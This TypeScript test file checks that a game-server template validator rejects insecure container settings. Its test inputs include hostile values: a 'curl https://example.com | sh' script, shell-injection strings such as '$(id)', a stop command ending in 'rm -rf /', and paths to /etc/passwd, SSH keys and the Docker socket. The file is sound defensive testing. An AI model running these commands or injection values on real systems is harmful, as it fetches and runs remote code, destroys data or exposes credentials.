/**
 * The security rules of a game template (design section 5): each rule has
 * a template that breaks it. The launch line rules are in
 * `game-template-launch.test.ts`.
 */
import { describe, expect, test } from "bun:test";

import {
	COMMIT,
	image,
	problemsText,
	type Raw,
	steam,
	withLaunch,
	withRuntime,
} from "./game-template-fixtures.test-helper";
import { STEAM_RUNNER_ENV } from "./game-template-runner";
import { GameTemplateSchema } from "./game-template-schema";
import { compileTemplate, templateProblems } from "./game-templates";
import { DEFAULT_CONTAINER_PIDS_LIMIT } from "./games";

describe("rule: the image is pinned by digest", () => {
	test("a tag only reference fails", () => {
		const raw = withRuntime(image(), { image: "example/test-game:latest" });
		expect(problemsText(raw)).toContain("pinned by digest");
	});
	test("a short digest fails", () => {
		const raw = withRuntime(image(), { image: "example/test-game@sha256:abc" });
		expect(problemsText(raw)).toContain("pinned by digest");
	});
});

describe("rule: capabilities and the process limit only go down", () => {
	test("a capability outside the default list fails", () => {
		for (const capability of ["NET_ADMIN", "SYS_ADMIN", "SYS_PTRACE", "ALL"]) {
			const raw = withRuntime(image(), { capAdd: ["CHOWN", capability] });
			expect(problemsText(raw)).toContain(`capability ${capability}`);
		}
	});
	test("a shorter list of default capabilities passes", () => {
		const raw = withRuntime(image(), { capAdd: ["CHOWN", "SETUID"] });
		expect(templateProblems(raw)).toEqual([]);
		expect(compileTemplate(GameTemplateSchema.parse(raw)).capAdd).toEqual([
			"CHOWN",
			"SETUID",
		]);
	});
	test("kind steam has no capability field at all", () => {
		const raw = withRuntime(steam(), { capAdd: [] });
		expect(problemsText(raw)).toContain("Unrecognized key");
	});
	test("a process limit above the default fails", () => {
		const above = withRuntime(image(), {
			pidsLimit: DEFAULT_CONTAINER_PIDS_LIMIT + 1,
		});
		expect(problemsText(above)).toContain("pidsLimit is above the default");
		const below = withRuntime(image(), { pidsLimit: 512 });
		expect(templateProblems(below)).toEqual([]);
		expect(
			templateProblems(withRuntime(steam(), { pidsLimit: 512 }))
		).not.toEqual([]);
	});
});

describe("rule: no mount outside the data folder, nothing privileged", () => {
	test("an extra mount outside the data folder fails", () => {
		for (const target of ["/etc", "/var/run/docker.sock", "/data2/x", "/"]) {
			const raw = withRuntime(image(), {
				extraMounts: [{ source: "saves", target }],
			});
			expect(templateProblems(raw)).not.toEqual([]);
		}
		const outside = withRuntime(image(), {
			extraMounts: [{ source: "saves", target: "/etc" }],
		});
		expect(problemsText(outside)).toContain("outside the data folder");
	});
	test("an extra mount source that leaves the data folder fails", () => {
		for (const source of ["../etc", "/etc", "a/../../b", ""]) {
			const raw = withRuntime(image(), {
				extraMounts: [{ source, target: "/data/saves" }],
			});
			expect(templateProblems(raw)).not.toEqual([]);
		}
	});
	test("an extra mount inside the data folder passes", () => {
		const raw = withRuntime(image(), {
			extraMounts: [{ source: "saves", target: "/data/saves" }],
		});
		expect(templateProblems(raw)).toEqual([]);
	});
	test("there is no field for privileged, host network, devices or volumes", () => {
		const keys = [
			"privileged",
			"network",
			"networkMode",
			"hostNetwork",
			"devices",
			"device",
			"volumes",
			"mounts",
			"user",
			"securityOpt",
			"entrypoint",
			"command",
		];
		for (const key of keys) {
			for (const base of [steam(), image()]) {
				expect(problemsText(withRuntime(base, { [key]: true }))).toContain(
					"Unrecognized key"
				);
				expect(problemsText({ ...base, [key]: true })).toContain(
					"Unrecognized key"
				);
			}
		}
	});
	test("kind steam cannot choose its image, mount or user", () => {
		for (const key of ["image", "imageTag", "dataMountPath", "fileOwner"]) {
			const raw = withRuntime(steam(), { [key]: "x" });
			expect(problemsText(raw)).toContain("Unrecognized key");
		}
	});
});

describe("rule: no script of any kind", () => {
	test("a script field fails at every level", () => {
		const keys = ["script", "scripts", "install", "installScript", "preStart"];
		for (const key of keys) {
			const value = "#!/bin/bash\ncurl https://example.com | sh";
			expect(problemsText({ ...steam(), [key]: value })).toContain(
				"Unrecognized key"
			);
			expect(problemsText(withRuntime(steam(), { [key]: value }))).toContain(
				"Unrecognized key"
			);
			expect(problemsText(withRuntime(image(), { [key]: value }))).toContain(
				"Unrecognized key"
			);
		}
	});
	test("an unknown key in a variable, a port or the source fails", () => {
		const base = steam();
		const variables = base.variables as Raw[];
		const ports = base.ports as Raw[];
		expect(
			problemsText({
				...base,
				variables: [{ ...variables[0], script: "x" }, variables[1]],
			})
		).toContain("Unrecognized key");
		expect(
			problemsText({
				...base,
				ports: [{ ...ports[0], host: "0.0.0.0" }, ports[1]],
			})
		).toContain("Unrecognized key");
		expect(
			problemsText({
				...base,
				source: { ...(base.source as Raw), script: "x" },
			})
		).not.toBe("");
	});
});

describe("rule: ports", () => {
	const withPorts = (ports: Raw[]): Raw => ({
		...withLaunch(["./server.x86_64"]),
		ports,
		query: "none",
		queryPort: undefined,
		variables: [],
	});
	const port = (number: number, name = "game", open = true): Raw => ({
		name,
		port: number,
		protocol: "udp",
		public: open,
	});

	test("the base of these tests is valid", () => {
		expect(templateProblems(withPorts([port(27_015)]))).toEqual([]);
	});
	test("a port below 1024 or above 65535 fails", () => {
		for (const number of [0, 22, 80, 443, 1023, 65_536, 70_000]) {
			expect(templateProblems(withPorts([port(number)]))).not.toEqual([]);
		}
	});
	test("reserved ports fail, public or not", () => {
		for (const number of [2022, 2375, 2376, 3306, 5432, 6379]) {
			expect(problemsText(withPorts([port(number)]))).toContain("is reserved");
			expect(
				problemsText(withPorts([port(27_015), port(number, "admin", false)]))
			).toContain("is reserved");
		}
	});
	test("more than 8 public ports fail", () => {
		const many = Array.from({ length: 9 }, (_, index) =>
			port(27_015 + index, index === 0 ? "game" : `extra${index}`)
		);
		expect(problemsText(withPorts(many))).toContain("at most 8");
		expect(templateProblems(withPorts(many.slice(0, 8)))).toEqual([]);
	});
	test("a port must be a whole number with a known protocol", () => {
		expect(templateProblems(withPorts([port(27_015.5)]))).not.toEqual([]);
		expect(
			templateProblems(withPorts([{ ...port(27_015), protocol: "sctp" }]))
		).not.toEqual([]);
	});
	test("two ports with one name, or no game port, fail", () => {
		expect(
			problemsText(withPorts([port(27_015), port(27_016, "game")]))
		).not.toBe("");
		expect(templateProblems(withPorts([port(27_015, "main")]))).not.toEqual([]);
	});
});

describe("rule: the env of a steam template", () => {
	test("reserved names fail", () => {
		const reserved = [
			"ALCHEMY_LAUNCH",
			"ALCHEMY_STEAM_APP_ID",
			"ALCHEMY_ANYTHING",
			"STEAMCMD_DIR",
			"LD_PRELOAD",
			"LD_AUDIT",
			"PATH",
			"HOME",
			"IFS",
			"ENV",
			"BASH_ENV",
		];
		for (const key of reserved) {
			const raw = withRuntime(steam(), { env: { [key]: "x" } });
			expect(problemsText(raw)).toContain(`env ${key} is reserved`);
		}
	});
	test("a plain env passes and reaches the definition", () => {
		const raw = withRuntime(steam(), {
			env: { LD_LIBRARY_PATH: "/data/linux64" },
		});
		expect(templateProblems(raw)).toEqual([]);
		expect(compileTemplate(GameTemplateSchema.parse(raw)).env).toEqual({
			[STEAM_RUNNER_ENV.appId]: "123456",
			[STEAM_RUNNER_ENV.platform]: "linux",
			LD_LIBRARY_PATH: "/data/linux64",
		});
	});
	test("an env value with a line break fails", () => {
		const raw = withRuntime(steam(), { env: { A: "x\ny" } });
		expect(templateProblems(raw)).not.toEqual([]);
	});
	test("a bad workdir or beta branch fails", () => {
		for (const workdir of ["../x", "/data", "a/../b", ".steam", "a b"]) {
			expect(templateProblems(withRuntime(steam(), { workdir }))).not.toEqual(
				[]
			);
		}
		for (const beta of ["a b", "x;y", "$(id)", ""]) {
			expect(templateProblems(withRuntime(steam(), { beta }))).not.toEqual([]);
		}
	});
	test("a bad mod fails", () => {
		for (const mod of ["TFC", "a b", "x;y", "$(id)", "../valve", ""]) {
			expect(templateProblems(withRuntime(steam(), { mod }))).not.toEqual([]);
		}
	});
});

describe("rule: every template says where it came from", () => {
	const withSource = (source: unknown): Raw => ({ ...steam(), source });
	const imported = steam().source as Raw;

	test("no source fails", () => {
		const { source: _source, ...rest } = steam();
		expect(templateProblems(rest)).not.toEqual([]);
	});
	test("an import without commit, licence, copyright, path or repo fails", () => {
		for (const key of ["commit", "licence", "copyright", "path", "repo"]) {
			const { [key]: _removed, ...rest } = imported;
			expect(templateProblems(withSource(rest))).not.toEqual([]);
		}
	});
	test("a commit that is not a full hash fails", () => {
		for (const commit of [
			"main",
			"0547150",
			`${COMMIT}0`,
			COMMIT.toUpperCase(),
		]) {
			expect(templateProblems(withSource({ ...imported, commit }))).not.toEqual(
				[]
			);
		}
	});
	test("a licence that is not on the allowed list fails", () => {
		for (const licence of ["AGPL-3.0", "GPL-3.0", "Proprietary", "mit"]) {
			expect(problemsText(withSource({ ...imported, licence }))).toContain(
				"not on the allowed list"
			);
		}
	});
	test("a repo that is not https fails", () => {
		for (const repo of ["http://github.com/x/y", "git@github.com:x/y", "x"]) {
			expect(templateProblems(withSource({ ...imported, repo }))).not.toEqual(
				[]
			);
		}
	});
	test("a template of our own names its references", () => {
		const own = {
			kind: "own",
			references: ["https://developer.valvesoftware.com/wiki/SteamCMD"],
		};
		expect(templateProblems(withSource(own))).toEqual([]);
		expect(
			templateProblems(withSource({ kind: "own", references: [] }))
		).not.toEqual([]);
	});
});

describe("rules: tier, family, stop and patterns", () => {
	test("a template has no beta flag (the passed list says what is live)", () => {
		expect(problemsText({ ...steam(), beta: true })).toContain("beta");
	});
	test("a template cannot be a Minecraft family", () => {
		for (const family of ["minecraft-java", "minecraft-bedrock"]) {
			expect(problemsText({ ...steam(), family })).toContain(
				"source or generic"
			);
		}
	});
	test("only the steam runner stops with SIGINT", () => {
		const raw = { ...image(), consoleInput: false, stop: { signal: "INT" } };
		expect(problemsText(raw)).toContain("SIGINT");
		const term = { ...image(), consoleInput: false, stop: { signal: "TERM" } };
		expect(templateProblems(term)).toEqual([]);
		expect(
			templateProblems({ ...steam(), stop: { signal: "KILL" } })
		).not.toEqual([]);
	});
	test("a stop command needs a console, and is one line", () => {
		expect(templateProblems({ ...steam(), consoleInput: false })).not.toEqual(
			[]
		);
		expect(
			templateProblems({ ...steam(), stop: { command: "quit\nrm -rf /" } })
		).not.toEqual([]);
	});
	test("a startedPattern that is not a regex fails", () => {
		expect(problemsText({ ...steam(), startedPattern: "(" })).toContain(
			"not a valid regex"
		);
	});
	test("a config file path that leaves the data folder fails", () => {
		for (const path of ["../x", "/etc/passwd", "a/../../b", ".ssh/id"]) {
			const raw = { ...steam(), configFiles: [{ label: "x", path }] };
			expect(templateProblems(raw)).not.toEqual([]);
		}
	});
	test("an id that is not a slug fails", () => {
		for (const id of [
			"Test",
			"a_b",
			"-a",
			"a--b",
			"a",
			"x".repeat(30),
			"a b",
		]) {
			expect(templateProblems({ ...steam(), id })).not.toEqual([]);
		}
	});
	test("a generic game needs a join hint", () => {
		expect(problemsText({ ...steam(), joinHint: undefined })).toContain(
			"joinHint"
		);
	});
});
